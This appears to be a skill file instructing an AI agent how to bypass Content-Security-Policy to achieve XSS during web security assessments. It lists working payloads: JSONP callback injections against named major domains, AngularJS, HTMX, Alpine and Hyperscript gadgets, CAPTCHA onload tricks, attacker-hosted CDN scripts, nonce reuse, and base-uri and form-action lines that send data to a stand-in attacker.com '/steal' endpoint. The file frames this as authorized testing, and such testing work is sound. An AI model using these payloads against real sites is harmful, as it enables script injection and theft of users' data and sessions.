---
name: csp-bypass
description: Bypass Content-Security-Policy to achieve XSS when CSP blocks inline scripts. Covers JSONP gadgets, framework abuse (Angular/HTMX/Alpine), missing directive exploitation, and nonce/hash weaknesses. Use when you have HTML injection but CSP prevents script execution.
---

# CSP Bypass

## Execution boundary

Use the agent's provided execution interfaces to implement this method in standard-library code, or use exposed browser, HTTP/DNS, socket, and file operations. Do not discover, install, or invoke host utilities or external security tools, including via subprocesses; do not call provider SDKs or capability-specific helper APIs. Target API requests and source/payload snippets describe the application being assessed. A missing named tool is not a blocker: implement its relevant logic directly. Only if an essential operation cannot be implemented with the available interfaces, identify that operation and explain what remains unverified.

## When to Use
- You have HTML injection (reflected or stored) but CSP blocks inline `<script>` execution
- Target has a CSP header and you need to evaluate it for weaknesses
- You found XSS in a CSP-protected application and need to escalate to full JS execution

## Triage: Parse the CSP First
Inspect the actual document response, including every `Content-Security-Policy` and `Content-Security-Policy-Report-Only` header and any CSP meta element. Keep policies separate: multiple enforcing policies must all allow an action. Use a normal document GET; a HEAD response may differ. Record the injection location, browser, and permitted test origin.

Check these conditions before choosing a payload. Permission in a policy is not an execution primitive by itself:
1. **`unsafe-inline` without nonce/hash** = inline `<script>alert(1)</script>` works directly
2. **`unsafe-eval`** permits string compilation where an existing executable script passes attacker input to it
3. **`data:` in script-src** = `<script src="data:text/javascript,alert(1)"></script>`
4. **`blob:` in script-src** permits an applicable blob URL if the attacker already has a way to create or reference one
5. **Missing `script-src` AND `default-src`** = no script restrictions at all
6. **`Report-Only` mode** = CSP is not enforced, only logged. Full XSS works.
7. **`strict-dynamic`** delegates trust from a trusted script to eligible scripts it creates; a usable loader gadget is still required
8. **`*` wildcard** may allow a controlled network source, subject to scheme, directive, and other policy restrictions

## Bypass Techniques

### 1. JSONP Callback Injection (most common bypass)
If CSP whitelists a domain that has a JSONP endpoint, inject a `<script>` tag pointing to it with your payload as the callback.

**Pattern**: `<script src="https://whitelisted.com/api?callback=alert(document.domain)//"></script>`

**Historical JSONP candidates by allowed domain** (availability, callback validation, MIME behavior, and allowed CSP paths must be checked; these entries are not confirmed current bypasses):

| CSP allows | JSONP endpoint |
|------------|----------------|
| `*.google.com`, `accounts.google.com` | `/o/oauth2/revoke?callback=` |
| `*.google.com`, `www.google.com` | `/complete/search?client=chrome&jsonp=` |
| `*.googleapis.com`, `maps.googleapis.com` | `/maps/api/js?callback=` |
| `apis.google.com` | `/js/googleapis.proxy.js?onload=` |
| `*.facebook.com`, `graph.facebook.com` | `/?id=1337&callback=` |
| `*.twitter.com`, `api.twitter.com` | `/1/statuses/oembed.json?callback=` |
| `*.youtube.com` | `/oembed?callback=` |
| `*.reddit.com` | `/.json?jsonp=` |
| `api.github.com` | `/search/code?callback=` |
| `*.wordpress.com`, `*.wordpress.org` | `?_jsonp=` |
| `*.bing.com` | `/osjson.aspx?JsonCallback=` |
| `api.flickr.com` | `/services/feeds/...?jsoncallback=` |
| `*.wikipedia.org` | `/w/api.php?callback=` |
| `*.paypal.com` | `/checkoutnow/remembered?callback=` |
| `*.amazon.com` | `/e/xsp/getAdj?callback=` |

**Callback parameter names to try**: `callback`, `cb`, `jsonp`, `_callback`, `jsonpCallback`, `_jsonp`, `func`, `onload`, `j`

**To find JSONP on an allowed origin:** Inspect documented or observed endpoints for callback parameters. Compare the normal response with a harmless identifier such as `cspProbe` in `callback`, `cb`, `jsonp`, or `_jsonp`. Confirm that the response is executable JavaScript invoking the chosen callback and that the callback syntax needed by the proof is accepted. A reflected string or JSON response alone is not a JSONP gadget.

### 2. AngularJS Template Injection
If CSP whitelists a CDN serving AngularJS (1.x), load it and use Angular directives instead of `<script>`.

**Historical AngularJS distribution origins**: `ajax.googleapis.com`, `cdn.jsdelivr.net`, `cdnjs.cloudflare.com`, `unpkg.com`, `code.angularjs.org`, `cdn.bootcdn.net`

**Version-dependent candidate (AngularJS 1.6+, with ng-csp):**
```html
<script src="https://cdn.jsdelivr.net/npm/angular@1.8.3/angular.min.js"></script>
<div ng-app ng-csp>
  <input autofocus ng-focus="$event.composedPath()|orderBy:'[].constructor.from([1],alert)'">
</div>
```

**Payload (ng-on-error, Angular 1.8.x)**:
```html
<script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.8.3/angular.min.js"></script>
<div ng-app><img src=x ng-on-error="$event.target.ownerDocument.defaultView.alert(origin)"></div>
```

**Special case -- Google reCAPTCHA bundles Angular**:
```html
<script src="https://www.google.com/recaptcha/about/js/main.min.js"></script>
<img src=x ng-on-error="$event.target.ownerDocument.defaultView.alert(1)">
```

### 3. CAPTCHA onload Callback
CAPTCHA loaders accept `onload` parameter that calls any global function:
```html
<script src="https://www.google.com/recaptcha/api.js?onload=alert"></script>
<script src="https://hcaptcha.com/1/api.js?onload=alert&render=explicit"></script>
<script src="https://challenges.cloudflare.com/turnstile/v0/api.js?onload=alert"></script>
```

### 4. CDN-Hosted Attacker JS
If CSP whitelists a CDN that serves user-uploaded content:
```html
<!-- jsDelivr serves any GitHub repo -->
<script src="https://cdn.jsdelivr.net/gh/attacker/repo/payload.js"></script>

<!-- unpkg serves any npm package -->
<script src="https://unpkg.com/attacker-package/payload.js"></script>

<!-- Shopify file hosting -->
<script src="https://cdn.shopify.com/s/files/1/.../payload.js"></script>
```

### 5. HTMX / Alpine / Hyperscript Gadgets
If CSP whitelists CDNs serving these frameworks:

**HTMX** (event trigger parser breakout):
```html
<script src="https://cdn.jsdelivr.net/npm/htmx.org"></script>
<div hx-trigger="x[1)}),alert(origin)//]">click</div>
```

**AlpineJS** (`x-init` executes JS):
```html
<script src="https://cdnjs.cloudflare.com/ajax/libs/alpinejs/3.10.5/cdn.min.js"></script>
<div x-init="alert(1)">test</div>
```

**Hyperscript** (`_` attribute is a JS DSL):
```html
<script src="https://unpkg.com/hyperscript.org"></script>
<x _="on load alert(1)">test</x>
```

### 6. Missing Directive Exploitation

**No `base-uri`** -- a base element may change later relative script resolution. The resolved URL must still satisfy applicable script policies; a nonce-authorized relative script is a particularly relevant case:
```html
<base href="https://attacker.com/">
<!-- Later relative URLs may resolve under this base; verify the final URL and CSP decision. -->
```

**No `object-src` and no restrictive `default-src` fallback** -- an embedded resource may be allowed. Flash/Java payloads apply only to explicitly supported legacy plugin environments:
```html
<object data="https://attacker.com/payload.swf"></object>
<embed src="https://attacker.com/payload.swf">
```

**No `form-action`** -- exfiltrate data via form submission:
```html
<form action="https://attacker.com/steal" method="POST">
  <!-- existing form fields get submitted to attacker -->
</form>
```

**No `frame-ancestors`** -- clickjacking (not XSS, but chainable):
```html
<iframe src="https://target.com/sensitive-action" style="opacity:0">
```

### 7. Nonce/Hash Weaknesses

**Predictable nonces** -- if nonce is static, reused, or based on timestamp:
```html
<!-- If nonce="abc123" is always the same -->
<script nonce="abc123">alert(1)</script>
```

**Nonce exposure** -- determine whether the attacker can learn a reusable nonce before execution. Reading it with JavaScript already requires a script primitive:
```javascript
// If nonce is in a meta tag or data attribute, read it and inject
document.querySelector('[nonce]').nonce
```

**`strict-dynamic` with nonce** -- a trusted script that creates a non-parser-inserted script from attacker input can delegate trust:
```html
<!-- Vulnerable trusted loader; user input controls the destination. -->
<script nonce="valid">
  const script = document.createElement("script");
  script.src = new URLSearchParams(location.search).get("script");
  document.head.appendChild(script);
</script>
```

### 8. Script Gadgets in Existing Libraries
If the page already loads a library, exploit its DOM-processing behavior:

**jQuery/Bootstrap selector-to-HTML behavior** (only for a version and call path that reparses attacker-controlled selector text):
```html
<!-- Inspect how the target library consumes this value; it is not arbitrary JS evaluation. -->
<button data-toggle="modal" data-target="<img src=x onerror=alert(1)>">test</button>
```

**Prototype.js `evalScripts`**:
```html
<!-- Prototype.js auto-evaluates scripts in AJAX responses -->
```

## Evaluation Procedure

1. Establish a harmless HTML-injection marker in the authorized page. Record which tags, attributes, encodings, and insertion position survive.
2. Determine the effective directive for each proposed action: `script-src-elem`/`script-src`, attribute handling, `default-src` fallback, nonce/hash rules, and every additional enforcing policy. Report-only policies do not constrain execution.
3. Extract allowed sources and match only those compatible with the injection surface. A CSP entry for a CDN does not prove that a particular path, version, redirect, or MIME type is usable.
4. For JSONP, confirm an executable callback response. For a framework gadget, confirm the exact library version, initialization, event trigger, and whether it requires string evaluation blocked by CSP. For user-content hosting, use an already-authorized controlled object and verify its script MIME type.
5. Reproduce with a harmless execution marker and a blocked control on the actual policy. Record CSP violations, final script URL, redirects, nonce handling, and visible behavior. A loaded resource without execution is insufficient.
6. For missing directives, distinguish XSS from form submission, framing, and navigation impact. An absent directive may fall back to `default-src`; `base-uri`, `form-action`, and `frame-ancestors` need separate evaluation.
7. Remove stored payloads and temporary controlled objects. Report the smallest working chain and the required user interaction.

The reference collections below are background material, not required services or authoritative proof that a payload still works. The method is complete without retrieving a gadget database.

## Chain With
- dom-vulnerability-detection (find HTML injection point that CSP blocks)
- dompurify-mxss-bypass (bypass sanitizer to get HTML injection, then bypass CSP)
- crlf-response-splitting (inject CSP-relaxing headers via CRLF)
- content-type-mime-diff (serve JS as different MIME type)

## References
- https://cspbypass.com/ (reference collection of JSONP and script gadgets)
- https://github.com/renniepak/CSPBypass
- https://book.hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
